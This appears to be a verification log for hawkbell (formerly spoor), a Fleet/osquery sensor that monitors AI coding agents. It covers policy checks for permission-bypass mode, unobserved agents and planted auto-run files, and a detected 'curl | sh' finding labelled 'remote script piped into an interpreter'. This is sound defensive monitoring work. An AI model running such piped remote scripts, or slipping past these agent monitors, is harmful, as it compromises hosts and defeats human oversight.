  policies evaluated as live queries (a row = pass):
  ok    spoor-c5-spoor - sensor is reporting                                   pass
  ok    spoor-c5-spoor - managed hooks effective for every AI agent            pass
  ok    spoor-c5-spoor - no high or critical agent detections in 24 h          fail
  ok    spoor-c5-spoor - no AI agent in permission-bypass mode                 pass
  ok    spoor-c5-spoor - no unpinned or inline-secret MCP server               pass
  ok    spoor-c5-spoor - no auto-run file planted in a project                 pass
  ok    spoor-c5-spoor - rules bundle is current                               pass
  ok    spoor-c5-spoor - inventory scan complete and recent                    pass
  ok    spoor-c5-spoor - no AI agent running unobserved                        pass
  ok    spoor-c5-spoor - no high or critical agent configuration failure       pass
  Fleet policy results after refetch:
  ok    spoor-c5-spoor - no high or critical agent detections in 24 h          fail
  ok    spoor-c5-spoor - inventory scan complete and recent                    pass
  ok    spoor-c5-spoor - managed hooks effective for every AI agent            pass
  ok    spoor-c5-spoor - no AI agent in permission-bypass mode                 pass
  ok    spoor-c5-spoor - no AI agent running unobserved                        pass
  ok    spoor-c5-spoor - no auto-run file planted in a project                 pass
  ok    spoor-c5-spoor - no high or critical agent configuration failure       pass
  ok    spoor-c5-spoor - no unpinned or inline-secret MCP server               pass
  ok    spoor-c5-spoor - rules bundle is current                               pass
  ok    spoor-c5-spoor - sensor is reporting                                   pass
  label membership after refetch:
  ok    spoor-c5-AI agents present                                             member
  ok    spoor-c5-spoor installed                                               member
  ok    spoor-c5-spoor sensor unhealthy                                        not member
  ok    spoor-c5-spoor tables unavailable                                      not member
[08:11:36] == scenario planted (extension), state database from the harness
  policies evaluated as live queries (a row = pass):
  ok    spoor-c5-spoor - sensor is reporting                                   pass
  ok    spoor-c5-spoor - managed hooks effective for every AI agent            fail
  ok    spoor-c5-spoor - no high or critical agent detections in 24 h          fail
  ok    spoor-c5-spoor - no AI agent in permission-bypass mode                 fail
  ok    spoor-c5-spoor - no unpinned or inline-secret MCP server               fail
  ok    spoor-c5-spoor - no auto-run file planted in a project                 fail
  ok    spoor-c5-spoor - rules bundle is current                               fail
  ok    spoor-c5-spoor - inventory scan complete and recent                    fail
  ok    spoor-c5-spoor - no AI agent running unobserved                        fail
  ok    spoor-c5-spoor - no high or critical agent configuration failure       fail
  Fleet policy results after refetch:
  ok    spoor-c5-spoor - inventory scan complete and recent                    fail
  ok    spoor-c5-spoor - managed hooks effective for every AI agent            fail
  ok    spoor-c5-spoor - no AI agent in permission-bypass mode                 fail
  ok    spoor-c5-spoor - no AI agent running unobserved                        fail
  ok    spoor-c5-spoor - no auto-run file planted in a project                 fail
  ok    spoor-c5-spoor - no high or critical agent configuration failure       fail
  ok    spoor-c5-spoor - no high or critical agent detections in 24 h          fail
  ok    spoor-c5-spoor - no unpinned or inline-secret MCP server               fail
  ok    spoor-c5-spoor - rules bundle is current                               fail
  ok    spoor-c5-spoor - sensor is reporting                                   pass
  label membership after refetch:
  ok    spoor-c5-AI agents present                                             member
  ok    spoor-c5-spoor installed                                               member
  ok    spoor-c5-spoor sensor unhealthy                                        not member
  ok    spoor-c5-spoor tables unavailable                                      not member
[08:12:32] == scenario removed (extension), state database from nowhere, removed
  state database removed: ls: cannot access '$S/fleetbin/run3/data/state.db': No such file or directory
  policies evaluated as live queries (a row = pass):
  ok    spoor-c5-spoor - sensor is reporting                                   fail
  ok    spoor-c5-spoor - managed hooks effective for every AI agent            fail
  ok    spoor-c5-spoor - no high or critical agent detections in 24 h          fail
  ok    spoor-c5-spoor - no AI agent in permission-bypass mode                 fail
  ok    spoor-c5-spoor - no unpinned or inline-secret MCP server               fail
  ok    spoor-c5-spoor - no auto-run file planted in a project                 fail
  ok    spoor-c5-spoor - rules bundle is current                               fail
  ok    spoor-c5-spoor - inventory scan complete and recent                    fail
  ok    spoor-c5-spoor - no AI agent running unobserved                        fail
  ok    spoor-c5-spoor - no high or critical agent configuration failure       fail
  Fleet policy results after refetch:
  ok    spoor-c5-spoor - inventory scan complete and recent                    fail
  ok    spoor-c5-spoor - managed hooks effective for every AI agent            fail
  ok    spoor-c5-spoor - no AI agent in permission-bypass mode                 fail
  ok    spoor-c5-spoor - no AI agent running unobserved                        fail
  ok    spoor-c5-spoor - no auto-run file planted in a project                 fail
  ok    spoor-c5-spoor - no high or critical agent configuration failure       fail
  ok    spoor-c5-spoor - no high or critical agent detections in 24 h          fail
  ok    spoor-c5-spoor - no unpinned or inline-secret MCP server               fail
  ok    spoor-c5-spoor - rules bundle is current                               fail
  ok    spoor-c5-spoor - sensor is reporting                                   fail
  label membership after refetch:
  ok    spoor-c5-AI agents present                                             not member
  ok    spoor-c5-spoor installed                                               member
  ok    spoor-c5-spoor sensor unhealthy                                        member
  ok    spoor-c5-spoor tables unavailable                                      not member
[08:13:29] cleanup
[08:13:35] extension unregistered from $S/fleetstack/osq/extensions.load, osqueryd restarted
[08:13:35] agent options restored: identical to the saved copy
[08:13:35] objects named spoor-c5-* left on the server: labels 0, reports 0, policies []
[08:13:40] spoor tables registered on the host: 0
[08:13:40] done: 0 failed checks
```

### The shared server and host afterwards

Checked after the final run (the agent options are compared with the copy
saved before the first run, at 07:30):

```
$ diff <(saved agent options before the first run) <(fleetctl get config --json | jq .spec.agent_options)
identical
$ labels (name, type):
All Hosts	builtin;All Linux	builtin;Android	builtin;CentOS Linux	builtin;Fedora Linux	builtin;MS Windows	builtin;Red Hat Linux	builtin;Ubuntu Linux	builtin;chrome	builtin;iOS	builtin;iPadOS	builtin;macOS	builtin;macOS 14+ (Sonoma+)	builtin;
$ policies: 0, reports: 0
$ wc -c extensions.load: 0
$ fleetctl get hosts
| 5e8102a2-f0ef-46ef-a315-39f770849362 | vm       | ubuntu   | 5.19.0          | online |
$ live: osquery_extensions, spoor tables, osquery_info
[{"name":"core","type":"core"}]
[{"host_display_name":"vm","host_hostname":"vm","n":"0"}]
[{"version":"5.19.0","extensions":"active"}]
$ pgrep osqueryd
21738 $S/dl/osquery/opt/osquery/bin/osqueryd --flagfile=$S/fleetstack/osq/osquery.flags --allow_unsafe
$ ls -la /etc/spoor
ls: cannot access '/etc/spoor': No such file or directory
```

Labels are Fleet's builtin ones only; no policy or report exists, as
before the first run. `/etc/spoor` is gone. The data directories that held
records of this sandbox's own sessions (first run, trial scans) were deleted;
the container host, the logs and the final run's work directory remain under
`$S/fleetbin`.

### Changes in this pass

- `cmd/spoor/scan.go` (defect found with the binary): `spoor scan --state`
  loaded the installed signed bundle but did not pass its version to the
  pipeline, so the heartbeat of a fresh state database had `bundle_version`
  empty, and a scan-only host (tier 2 without the daemon) failed "rules
  bundle is current" with a current bundle installed. Now the scan's
  heartbeat names it, as the daemon's does. Test
  `TestScanStateRecordsBundleVersion` (before the fix: `scan heartbeat: mode
  "scan", bundle_version "", want scan and 7`). Seen with the binary in the
  container on a fresh database, bundle 1 installed and trusted: the scan's
  heartbeat had `bundle_version` `''` before the fix and `'1'` after.
- `deploy/fleet/verify.sh`: the binary mode above (signed bundle, "hook"
  scenario, table listing for "hook", the database source in each scenario
  line, a background daemon stopped on exit); `wait_tables N POLLS` gives up
  without ending the run, and a poll the host did not answer reads as `?`,
  never as 0 tables; tier 3 restarts osqueryd when ATC tables stay
  registered; cleanup reports spoor tables left on the host. Tests
  `TestVerifyShBinaryScenarios` (a fake binary records every call, the
  daemon being up when the hook runs, the payload and the configuration) and
  `TestVerifyShWaitTablesGivesUp` in `internal/fleetgen/scripts_test.go`.
- `test/e2e/fleet_test.go`: expectations for the "hook" scenario, and a
  failure if the stock profile loses the policy key it relies on.

### Not verified with the binary

- The healthy and hook databases were written by the binary in a container
  (this host's kernel, machine-id and hostname, a clean root), not from this
  sandbox's own accounts, for the reasons in the first run.
- The agent process is a copy of `sleep`. The healthy daemon runs 20 s,
  shorter than the engine's 60 s `BlindAfter`, so the idle process reads
  `partial`; a real agent idle for more than a minute after it starts reads
  `blind` until its first record (`internal/engine/doc.go`), which fails "no
  AI agent running unobserved".
- Only the curl | sh finding came from the binary. The planted findings of
  the other "no X" policies, and the 2-hour and 25-hour heartbeats, still
  come from the harness.
- The hook ran in observe mode; guard mode was not exercised here.

## Rerun after the rename (2026-11-12)

This section was run after the rename, with the hawkbell binary and the
regenerated content; names below are the new ones. Same shared stack as
above: Fleet 4.94.1 (Free), fleetctl 4.94.1, host `vm` with plain osquery
5.19.0. The tree was the uncommitted rename on top of commit 253369f.
Paths under the build scratchpad are shortened to `$S`; `$V` is
`$S/rename/verify`.

**Result: 240 checks, 240 passed, 0 failed, both tiers**, the same count
and outcome as the final run before the rename (10 scenarios x 24 checks:
10 policies as live queries, 10 Fleet policy results after a refetch, 4
labels).

### Setup

```
$ cd hawkbell && CGO_ENABLED=0 go build -trimpath -o $V/bin/hawkbell ./cmd/hawkbell
$ $V/bin/hawkbell version
hawkbell dev (253369f92f63-dirty, 2026-11-12T14:48:47Z) go1.26.0 linux/amd64
$ strings $V/bin/hawkbell | grep -ci spoor
0
```

The binary mode is the one described under "With the spoor binary", with
the new names:

- `HAWKBELL_BIN` was `$V/fleet/bin/hawkbell-ctr`, the same container
  wrapper as `spoor-ctr` (`mirror.gcr.io/library/redis:7`, `--network
  none`, this host's `/etc/machine-id` and hostname, `$V/bin/hawkbell`
  mounted read-only at `/usr/bin/hawkbell`, `$V/fleet` mounted at the same
  path). Its root has the same `~/.claude/` and `~/.claude.json` (one stdio
  MCP server pinned to `@modelcontextprotocol/server-filesystem@2025.8.21`).
- The managed hooks were written by the renamed binary in that container:
  `HAWKBELL_CTR_ETC_MODE=rw hawkbell-ctr hooks install --scope managed
  --agents claude-code` printed `claude-code  managed  create
  /etc/claude-code/managed-settings.d/50-hawkbell.json`; `hooks status`
  then reported `managed`.
- `$WORK/bin/hawkbell` (the path the "hawkbell installed" label looks for)
  and the extension `$V/fleet/hawkbell.ext` are byte-identical copies of the
  binary.

One change from the earlier run: **the host's `/etc` was not touched.** The
extension reads its data directory from `/etc/hawkbell/hawkbell.yaml`, so
the earlier run created `/etc/spoor` on the host. This run instead used
`OSQUERY_RESTART=$V/fleet/bin/restart-osqueryd-ns`, which restarts the
enrolled osqueryd (same flagfile, same command as ENV.md) inside a private
mount namespace (`unshare -m --propagation private`) whose `/etc` is an
overlay with a fresh upper directory under `$V/fleet/ns`, and
`$V/fleet/etc-hawkbell` bind-mounted on `/etc/hawkbell`. That directory held
`data_dir: $V/fleet/run/data`. The extension, started by osqueryd without
arguments, found the file as shipped and, running as root, wrote
`/etc/hawkbell/host_id` into the bind-mounted directory: the Fleet host UUID
`5e8102a2-f0ef-46ef-a315-39f770849362`. During the run the host had no
`/etc/hawkbell` (checked while the extension tier ran: osqueryd was in mount
namespace `4026532274`, the host in `4026531832`).

Command:

```
FLEETCTL=$V/fleet/bin/fleetctl FLEET_HOST=vm WORK=$V/fleet/run PREFIX=hawkbell-c5- \
HAWKBELL_BIN=$V/fleet/bin/hawkbell-ctr \
EXT_LOAD=$S/fleetstack/osq/extensions.load EXT_BIN=$V/fleet/hawkbell.ext \
OSQUERY_RESTART=$V/fleet/bin/restart-osqueryd-ns ./deploy/fleet/verify.sh
```

### Server state: saved before, restored after

Before the run (16:12): `fleetctl get config --json` and `--yaml` saved
(agent options 920 bytes, the same size as before the rename), 0 policies,
0 reports, only Fleet's builtin labels, `osquery_extensions` = `core`, 0
`hawkbell_*` or `spoor_*` tables registered on the host, `extensions.load`
empty. `verify.sh` saves and restores the agent options itself; its cleanup
confirmed them identical and no `hawkbell-c5-*` object left. Its last
restart left osqueryd in the private namespace, so osqueryd was then
restarted once more with ENV.md's command in the host's namespace
(`$V/fleet/bin/restart-osqueryd-host`). Checked afterwards:

```
agent options: identical to the copy saved at 16:12 (jq -S diff); the whole fleetctl get config --json also identical
labels: identical to the saved list (builtin only); policies 0; reports 0
extensions.load: 0 bytes
osqueryd: one process, in the host's mount namespace (4026531832)
live: [{"name":"core","type":"core"}]   hawkbell_* and spoor_* tables: 0   osquery 5.19.0, extensions active
fleetctl get hosts: vm online
/etc/hawkbell on the host: does not exist
```

The two temporary reports of the Fluent Bit smoke test
(`deploy/fluent-bit/VERIFIED.md`, rerun section) were applied at 16:31:18
and deleted at 16:31:36; the checks above were repeated afterwards at
16:32: still identical, 0 policies, 0 reports.

### What differs from the final run before the rename

The whole log was compared with the pre-rename final run's log after
mapping `spoor` to `hawkbell` and `SPR-` to `HB-`, removing timestamps,
work directory paths, the version string and the extension socket suffix,
and collapsing column padding. One line differs: the earlier run logged
`9 ATC tables still registered after the agent options were restored;
restarting osqueryd`. This time osquery dropped the ATC tables within 13 s
of the restore, so `verify.sh` did not restart it before registering the
extension. Every check result, table row count, report row count, label
and the extension's registration (`name hawkbell`, `version dev`,
`type extension`) are the same.

From the binary, as before: the healthy scenario passes every policy (ATC
and extension); in the hook scenario only "no high or critical agent
detections in 24 h" fails, live and in Fleet. The run's outbox holds the
finding made from the hook's record, now `HB-EXEC-001` "Remote script
piped into an interpreter", severity high, agent `claude-code`, at
16:15:50 (ATC) and 16:25:07 (extension). The hook scenario's tables: agents
2, mcp_servers 1, extensions 15, posture 5, detections 1, sessions 1,
agent_processes 1, coverage 1, health 1 (unchanged).

Excerpt (lines omitted where marked `...`; nothing else edited):

```
[16:13:28] Fleet 4.94.1, host vm (id 1), work dir $S/rename/verify/fleet/run
[16:13:33] osquery 5.19.0
[16:13:33] saved agent options (920 bytes) to $S/rename/verify/fleet/run/agent-options.before.json
[16:13:33] fleetctl gitops --dry-run deploy/fleet/gitops/default.yml
  [+] would've created 4 labels
  [+] would've applied certificate authorities
  [+] would've applied 4 scripts
  [+] would've applied fleet config
  [+] would've applied MDM profiles
  [+] would've applied enroll secrets
  [+] would've applied 10 policies
  [+] would've applied 4 reports
  [!] gitops dry run succeeded
[16:13:34] harness wrote specs, merged agent options and expectations for DB $S/rename/verify/fleet/run/data/state.db
  [+] applied fleet config
  [+] applied 4 reports
  [+] applied 4 labels
  [+] applied 10 policies
[16:13:34] hawkbell binary: hawkbell dev (253369f92f63-dirty, 2026-11-12T14:48:47Z) go1.26.0 linux/amd64
  installed bundle version 1 (14 files) under $S/rename/verify/fleet/run/data/bundle
[16:13:35] == tier 2: ATC
[16:13:40] all 9 hawkbell tables registered through ATC
[16:13:40] == scenario healthy (ATC), state database from the hawkbell binary
...
[16:15:47] == scenario hook (ATC), state database from the hawkbell binary
  live query of every hawkbell table:
        hawkbell_agents              2 rows; columns: asset_id,catalog_id,change,confidence,evidence,first_seen,hooks,host_display_name,host_hos
        hawkbell_mcp_servers         1 rows; columns: asset_id,auth_mode,command,ecosystem,env_keys,first_seen,host_display_name,host_hostname,l
        hawkbell_extensions          15 rows; columns: asset_id,first_seen,host_display_name,host_hostname,kind,last_changed,last_seen,name,owner
        hawkbell_posture             5 rows; columns: actual,agent_id,asset_id,check_id,first_seen,host_display_name,host_hostname,last_seen,own
        hawkbell_detections          1 rows; columns: agent_id,category,confidence,count,dedup_key,enforced,event_id,host_display_name,host_host
        hawkbell_sessions            1 rows; columns: agent_id,coverage,detections,host_display_name,host_hostname,last_event,max_severity,path,
        hawkbell_agent_processes     1 rows; columns: agent_id,container_id,exe,first_seen,flags,host_display_name,host_hostname,last_seen,path,
        hawkbell_coverage            1 rows; columns: agent_id,hooks,host_display_name,host_hostname,path,processes,state,transcript,updated,use
        hawkbell_health              1 rows; columns: bundle_version,catalog_version,detections,dropped,errors,events_in,events_out,heartbeat,ho
  policies evaluated as live queries (a row = pass):
  ok    hawkbell-c5-hawkbell - sensor is reporting                             pass
  ok    hawkbell-c5-hawkbell - managed hooks effective for every AI agent      pass
  ok    hawkbell-c5-hawkbell - no high or critical agent detections in 24 h    fail
  ok    hawkbell-c5-hawkbell - no AI agent in permission-bypass mode           pass
  ok    hawkbell-c5-hawkbell - no unpinned or inline-secret MCP server         pass
  ok    hawkbell-c5-hawkbell - no auto-run file planted in a project           pass
  ok    hawkbell-c5-hawkbell - rules bundle is current                         pass
  ok    hawkbell-c5-hawkbell - inventory scan complete and recent              pass
  ok    hawkbell-c5-hawkbell - no AI agent running unobserved                  pass
  ok    hawkbell-c5-hawkbell - no high or critical agent configuration failure pass
  Fleet policy results after refetch:
  ok    hawkbell-c5-hawkbell - no high or critical agent detections in 24 h    fail
  ok    hawkbell-c5-hawkbell - inventory scan complete and recent              pass
  ok    hawkbell-c5-hawkbell - managed hooks effective for every AI agent      pass
  ok    hawkbell-c5-hawkbell - no AI agent in permission-bypass mode           pass
  ok    hawkbell-c5-hawkbell - no AI agent running unobserved                  pass
  ok    hawkbell-c5-hawkbell - no auto-run file planted in a project           pass
  ok    hawkbell-c5-hawkbell - no high or critical agent configuration failure pass
  ok    hawkbell-c5-hawkbell - no unpinned or inline-secret MCP server         pass
  ok    hawkbell-c5-hawkbell - rules bundle is current                         pass
  ok    hawkbell-c5-hawkbell - sensor is reporting                             pass
  label membership after refetch:
  ok    hawkbell-c5-AI agents present                                          member
  ok    hawkbell-c5-hawkbell installed                                         member
  ok    hawkbell-c5-hawkbell sensor unhealthy                                  not member
  ok    hawkbell-c5-hawkbell tables unavailable                                not member
[16:17:46] == scenario planted (ATC), state database from the harness
...
[16:18:42] == scenario stale (ATC), state database from the harness
...
[16:19:37] == scenario stale25h (ATC), state database from the harness
...
[16:20:36] == scenario removed (ATC), state database from nowhere, removed
...
[16:21:32] == reports (stock profile and opt-in exec reports) as live queries on the healthy database
        hawkbell - detections                                          [darwin,linux,windows] 0 rows
        hawkbell - AI inventory (packed)                               [darwin,linux,windows] 1 rows
        hawkbell - telemetry coverage                                  [darwin,linux,windows] 1 rows
        hawkbell - sensor health                                       [darwin,linux,windows] 1 rows
        hawkbell opt-in - agent child processes (Linux, audit)         [linux] 0 rows
        hawkbell opt-in - agent child processes (macOS, EndpointSecurity) [darwin] error: no such table: es_process_events
        hawkbell opt-in - agent child processes (Windows, ETW)         [windows] error: no such table: process_etw_events
[16:22:29] == tier 3: osquery extension $S/rename/verify/fleet/hawkbell.ext
  [+] applied fleet config
[16:22:42] ATC tables gone; registering the extension in $S/fleetstack/osq/extensions.load
  [{"host_display_name":"vm","host_hostname":"vm","name":"hawkbell","path":"/run/osqt/osquery.em.47810","type":"extension","version":"dev"}]
[16:22:58] == scenario healthy (extension), state database from the hawkbell binary
...
[16:25:04] == scenario hook (extension), state database from the hawkbell binary
...
[16:27:03] == scenario planted (extension), state database from the harness
...
[16:27:58] == scenario removed (extension), state database from nowhere, removed
...
[16:28:57] cleanup
[16:29:04] extension unregistered from $S/fleetstack/osq/extensions.load, osqueryd restarted
[16:29:04] agent options restored: identical to the saved copy
[16:29:04] objects named hawkbell-c5-* left on the server: labels 0, reports 0, policies []
[16:29:09] hawkbell tables registered on the host: 0
[16:29:09] done: 0 failed checks
```

### GitOps dry runs (section 2 repeated)

After the run had removed its objects, with the same scratch files as
section 2 (copies of `deploy/fleet` with a `default.yml` naming the
fleetd or builtin profile and `controls: {scripts: []}`):

| Dry run | Result |
|---|---|
| `gitops/default.yml` (stock, 4 scripts, tier-3 agent options), inside verify.sh | 4 labels, 4 scripts, 10 policies, 4 reports, succeeded |
| fleetd profile + opt-in, `agent-options.example.yml` | 4 labels, 0 scripts, 10 policies, 7 reports, succeeded |
| builtin profile + opt-in, `agent-options.base.example.yml` | 1 label, 0 scripts, 2 policies, 4 reports, succeeded |
| `default.yml` + `fleets/workstations.yml` (Premium example) | exit 1, the same 3 errors: `install_software.package_path URL https://downloads.example.com/hawkbell/0.1.0/hawkbell_0.1.0_linux_amd64.deb not found on team: ../../software/hawkbell-deb.package.yml`, and the same for the rpm and the macOS pkg |
| the Premium example without `install_software` and `software` | team file skipped on Free; 4 labels, 4 scripts, 10 policies, 4 reports, succeeded |

All five match section 2.

### Install scripts (section 4 repeated)

```
$ HAWKBELL_E2E_FLEET=1 go test -tags e2e ./test/e2e -run FleetInstallScripts -v -count=1
    fleet_test.go:661: install:
        hawkbell install: osquery (osqueryd) restarts in 10 s to load /work/root/usr/lib/hawkbell/hawkbell.ext
        hawkbell install: hawkbell-fake-1 installed at /work/root/usr/bin/hawkbell (tier extension)
--- PASS: TestFleetInstallScripts (1.52s)
ok  	github.com/thomastysong/thomastysong/hawkbell/test/e2e	1.524s
```

Script sizes in characters (Fleet's limit is 10,000; a unit test in
`internal/fleetgen` fails at 10,000 or more), at HEAD before the rename and
after it:

| Script | Before | After |
|---|---|---|
| install-hawkbell.sh | 9,925 | 9,992 |
| install-hawkbell.ps1 | 8,397 | 8,478 |
| uninstall-hawkbell.sh | 3,067 | 3,133 |
| uninstall-hawkbell.ps1 | 2,492 | 2,519 |
| register-extension.sh | 2,441 | 2,471 |
| register-extension.ps1 | 2,175 | 2,193 |

The longer name leaves `install-hawkbell.sh` 8 characters under the limit.

### Unit tests

`go test -count=1 ./internal/fleetgen/... ./packaging/... ./deploy/...`:
155 tests and subtests, all passed. The worst-case packed report sizes are
unchanged: stock 369,492 bytes, fleetd 223,264 bytes, builtin 124,326 bytes.

### Not rerun

Sections 3 (ATC and the extension together) and 6 (osquery path handling)
were not repeated: they test osquery's behaviour, not hawkbell's content.
The first and second runs of the binary section are superseded by the run
above.

## Script changes after the rename (2026-11-12)

Run on the same sandbox, with the working tree on top of commit 6d0d308.
Only the scripts and `verify.sh` changed; the generated library, the
agent options and the GitOps files are as in the rerun above (the Premium
example gained a comment), so the live Fleet run and the dry runs were not
repeated.

What changed:

- `install-hawkbell.sh` no longer writes the drop-in
  `hawkbell.service.d/10-outbox-group.conf`. It only repeated
  `Group=hawkbell`, which the unit the script writes already carries in
  `[Service]` (as `packaging/systemd/hawkbell.service` does).
  `uninstall-hawkbell.sh` still removes the drop-in from hosts where an
  earlier script wrote it.
- The `atc` tier of both install scripts deletes the `hawkbell.ext` copy
  (the shell script also its directory when empty; the PowerShell script
  renames `hawkbell.ext.exe` to `.old` first, as Windows does not delete
  a running executable). Before, it only removed the `extensions.load`
  line.
- `install-hawkbell.sh` takes a download directory `V` that the four
  default URLs share, and has shorter comments, so that it fits Fleet's
  limit with real hashes (below).
- `verify.sh` exits nonzero when a check failed or the restored agent
  options differ from the saved copy (that difference now counts as a
  failed check). The runs recorded above exited 0 with failed checks.

Install scripts in a Debian container (section 4's test, extended: the
unit carries `Group=hawkbell` and no drop-in is written; the `atc` tier
leaves neither `hawkbell.ext` nor `/usr/lib/hawkbell`; uninstall removes
a drop-in planted before it runs):

```
$ HAWKBELL_E2E_FLEET=1 go test -tags e2e ./test/e2e -run FleetInstallScripts -v -count=1
=== RUN   TestFleetInstallScripts
    fleet_test.go:664: install:
        hawkbell install: osquery (osqueryd) restarts in 10 s
        hawkbell install: hawkbell-fake-1 installed at /work/root/usr/bin/hawkbell (tier extension)
--- PASS: TestFleetInstallScripts (1.53s)
PASS
ok  	github.com/thomastysong/thomastysong/hawkbell/test/e2e	1.532s
```

With `rm -f "$EXT"` disabled in the `atc` branch, the same test failed
with `atc tier left usr/lib/hawkbell/hawkbell.ext` and `atc tier left
usr/lib/hawkbell`, so it checks the deletion.

Script sizes in characters, as shipped and with a 64-character hash in
place of every `REPLACE_WITH_SHA256` (Fleet refuses 10,000 or more;
`TestScriptsFitWithRealHashes` requires at least 300 to spare with the
hashes filled in):

| Script | As shipped | With real hashes |
|---|---|---|
| install-hawkbell.sh | 9,492 | 9,672 (4 hashes) |
| install-hawkbell.ps1 | 8,795 | 8,885 (2 hashes) |
| uninstall-hawkbell.sh | 3,199 | no hashes |
| uninstall-hawkbell.ps1 | 2,519 | no hashes |
| register-extension.sh | 2,471 | no hashes |
| register-extension.ps1 | 2,193 | no hashes |

Before this change `install-hawkbell.sh` was 9,992 characters, 10,172
with the hashes: over the limit.

`sh -n`, `dash -n` and `bash -n` pass for the three shell scripts and
`bash -n` for `verify.sh`. `verify.sh` was not run against the live
server; `TestVerifyShExitStatus` runs its exit trap against a fake
fleetctl (all checks passed: exit 0; two failed checks: exit 1; stopped
by `die`: exit 1; restored agent options differ: exit 1, "done: 1 failed
checks").

`go test -count=1 -v ./internal/fleetgen/... ./packaging/... ./deploy/...`:
158 tests and subtests passed, none failed or skipped.

Not run: the PowerShell scripts (no Windows host, no pwsh); the
`TestATCTierRemovesExtensionCopy` check of the PowerShell branch reads
the script's text only. The macOS branch of the shell scripts. systemd
itself (the container test uses a fake `systemctl`).

### Follow-up: Windows `.old` deletion after the restart (2026-11-12)

Same day, after a review of the section above. `install-hawkbell.ps1`'s
detached restart command now ends with `Start-Sleep -Seconds 5;
Remove-Item -Force -ErrorAction SilentlyContinue -Path '$Ext.old'`, as
`uninstall-hawkbell.ps1` already did for its directory. Before, when the
`atc` tier renamed a `hawkbell.ext.exe` that osquery was running, the
same-run `Remove-Item` failed silently (osquery restarts only 10 seconds
after the script ends) and the `.old` stayed until the next run of an
install or uninstall script. The extension tier's rename of a running
copy is cleaned up by the same command. Only the script's text is
tested: `TestATCTierRemovesExtensionCopy` now requires the `Remove-Item`
of `$Ext.old` after `Restart-Service` in that command; with the addition
removed it failed with "the detached restart does not delete $Ext.old
after Restart-Service". Not run on Windows (no Windows host, no pwsh).

New size of `install-hawkbell.ps1`, which replaces its row in the table
above (`go test -count=1 -run TestScriptsFitWithRealHashes -v
./internal/fleetgen`):

```
deploy_test.go:86: install-hawkbell.sh: 9492 characters as shipped, 9672 with real hashes
deploy_test.go:86: install-hawkbell.ps1: 8897 characters as shipped, 8987 with real hashes
```

`HAWKBELL_E2E_FLEET=1 go test -tags e2e ./test/e2e -run
'^TestFleetInstallScripts$' -v -count=1` (shell scripts, unchanged since
the section above): `--- PASS: TestFleetInstallScripts (1.43s)`.

## Final runs on the repaired tree (2026-12-11)

Run after the second red team (redteam/release-1e07b36/), on the same
shared stack: Fleet 4.94.1 (Free), fleetctl 4.94.1, host `vm` with plain
osquery 5.19.0. Paths under the build scratchpad are shortened to `$S`;
`$V` is `$S/rt2/verify`.

There were two binaries. Runs A to C used commit 182f204 plus the fix for
a defect a dry scan found while preparing them (lead-systemhooks, below).
A review of that fix found three more defects (lead-changereemit,
lead-disableallhooks, lead-post020evidence), fixed in the same change.
Runs D, D2 and E repeat the check with the final tree, the one committed
with this section (its binary differs from a build of the committed tree
only in one embedded README; see Setup).

What it adds to the runs above:

- **Regenerated content.** Every policy query and the "sensor unhealthy"
  label now bound the heartbeat on both sides (at most 5 minutes ahead of
  the host's clock). This is the first time Fleet rendered and ran the
  changed SQL, which the cross-owner audit of the repairs had left to the
  lead (item F7-x3, a lead-only item that audit.md does not list).
- **Two new scenarios on both tiers**, which the Fleet lens asked for as
  hand checks (fleet.md: fleet-2 and fleet-4) and verify.sh now runs: `future` (the harness database with its
  heartbeat moved 6 hours ahead) and `notdb` (the state database replaced
  by a file that is not SQLite). Expected and checked: every policy fails
  in both; "sensor unhealthy" is a member in both; "AI agents present" is
  a member with `future` and not with `notdb` (as with `removed`).
- **Codex CLI and Gemini CLI next to Claude Code**, all three with
  hawkbell's managed hooks (the lead's item at the end of audit-F8-x6 in
  redteam/release-1e07b36/audit.md).

### Setup

```
$ cd hawkbell && CGO_ENABLED=0 go build -trimpath -o $V/bin/hawkbell ./cmd/hawkbell
$ $V/bin/hawkbell version
hawkbell dev go1.26.0 linux/amd64
```

The binary of runs A to C had sha256 `095d6275…`, the final one (runs D,
D2 and E) `80d68bde…`. The final binary was built from this tree before
two edits that change no code: `deploy/fleet/README.md`, which the binary
embeds, was edited to cite these runs, and the doc comment at the top of
`internal/hookinstall/hookswitch/hookswitch.go` grew by three lines, which
moves the line numbers the binary records for the code below it. A
`-trimpath` build of the committed tree therefore gives different bytes
(`59255f21…`). With those two files as they were (the README as the
binary holds it, from `hawkbell export fleet`, and the one-line comment)
the same build gives `80d68bde…` again.

`HAWKBELL_BIN` was `$V/fleet/bin/hawkbell-ctr`, the container wrapper
described under "Rerun after the rename" (`mirror.gcr.io/library/redis:7`,
Debian 12, `--network none`, this host's `/etc/machine-id` and hostname,
the binary mounted read-only at `/usr/bin/hawkbell`), with more in its
root:

- root's `~/.claude/` and `~/.claude.json` as before (one stdio MCP server
  pinned to a version);
- Codex CLI 0.63.0 and Gemini CLI as npm global layouts under
  `/usr/local/lib/node_modules` (`@openai/codex`, `@google/gemini-cli`).
  These are the packages' `package.json` (name, version, bin) only, not
  their code: discovery reads the manifest and runs nothing it finds.
  Gemini CLI was 0.18.0 in run A and 0.71.1 from run B on. Except in run
  C there is no `~/.codex` or `~/.gemini`: no account has run either;
- the managed hooks for the three agents, written by the binary in that
  container:
  `HAWKBELL_CTR_ETC_MODE=rw hawkbell-ctr hooks install --scope managed --agents claude-code,codex,gemini-cli`
  wrote `/etc/claude-code/managed-settings.d/50-hawkbell.json`,
  `/etc/codex/requirements.toml` and `/etc/gemini-cli/settings.json`.

For runs D, D2 and E, the extension `$V/fleet/hawkbell.ext` and
`$WORK/bin/hawkbell` are copies of the final binary. For runs A to C
only the `$WORK/bin/hawkbell` copies (`095d6275…`) survive:
`hawkbell.ext` and `$V/bin/hawkbell` were replaced before run D. For the
extension tier,
`OSQUERY_RESTART` restarted the enrolled osqueryd (its own flagfile only,
as ENV.md describes) in a private mount namespace. In that namespace
`/etc` is an overlay with a fresh upper directory, and
`$V/fleet/etc-hawkbell` is bind-mounted on `/etc/hawkbell`, so the
extension finds `/etc/hawkbell/hawkbell.yaml` as shipped while the host's
`/etc` is untouched. After the last run osqueryd was restarted in the
host's namespace (below).

Command (run D2; runs A and B were the same with `WORK=$V/fleet/run` and
`$V/fleet/runB`; runs C and E had no `EXT_*` or `OSQUERY_RESTART`, so ATC
only). Before runs A, B and D2, `$V/fleet/etc-hawkbell/hawkbell.yaml`
was set to `data_dir: $WORK/data` (by hand before A and B, by
`runD2.sh` for D2); before the discarded first attempt of run D it was
not (below):

```
